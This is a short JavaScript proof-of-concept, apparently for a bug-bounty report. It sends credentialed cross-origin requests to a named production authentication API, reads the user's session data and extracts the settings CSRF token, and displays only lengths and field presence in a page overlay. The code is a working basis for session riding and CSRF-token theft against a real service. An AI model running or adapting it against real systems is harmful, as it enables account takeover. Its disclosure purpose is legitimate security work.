/* Authorised bug bounty PoC. READ-ONLY. Two GETs against the researcher's OWN identity.
   No POST is issued. Nothing is transmitted off the page: only lengths and field presence
   are rendered into the DOM. */
(function () {
  var API = 'https://consumer-api.prod.auth.bild.de';
  function out(s) {
    var d = document.getElementById('zq9box');
    if (!d) {
      d = document.createElement('div'); d.id = 'zq9box';
      d.style.cssText = 'position:fixed;top:0;left:0;right:0;z-index:2147483647;background:#002b5c;' +
        'color:#fff;font:bold 20px/1.45 Arial,Helvetica,sans-serif;padding:16px 20px;white-space:pre-wrap';
      (document.body || document.documentElement).appendChild(d);
    }
    d.textContent = s;
  }
  var L = ['zq9mark origin=' + document.domain];
  function show() { out(L.join('\n')); }
  show();
  fetch(API + '/sessions/whoami', { credentials: 'include' })
    .then(function (r) { return r.text().then(function (t) { return [r.status, t]; }); })
    .then(function (a) {
      L.push('GET /sessions/whoami -> ' + a[0] + ', ' + a[1].length + ' B; identity=' +
        (a[1].indexOf('"identity"') > -1) + ' email=' + (a[1].indexOf('"email"') > -1) +
        ' devices=' + (a[1].indexOf('"devices"') > -1));
      show();
      return fetch(API + '/self-service/settings/browser', { credentials: 'include' });
    })
    .then(function (r) { return r.text().then(function (t) { return [r.status, t]; }); })
    .then(function (a) {
      var tok = '';
      try { (JSON.parse(a[1]).ui.nodes || []).forEach(function (n) {
        if (n.attributes && n.attributes.name === 'csrf_token') tok = n.attributes.value || ''; }); } catch (e) { }
      L.push('GET /self-service/settings/browser -> ' + a[0] + ', ' + a[1].length + ' B; csrf_token length=' + tok.length);
      L.push('(read-only: no POST was issued by this script)');
      var mark = 'zq9mark_' + a[1].length + '_csrf' + tok.length;
      try { top.document.title = mark; } catch (e) { }
      document.title = mark; show();
    })
    .catch(function (e) {
      L.push('REFUSED by the browser: ' + e);
      try { top.document.title = 'zq9mark_refused'; } catch (_) { } document.title = 'zq9mark_refused'; show();
    });
})();
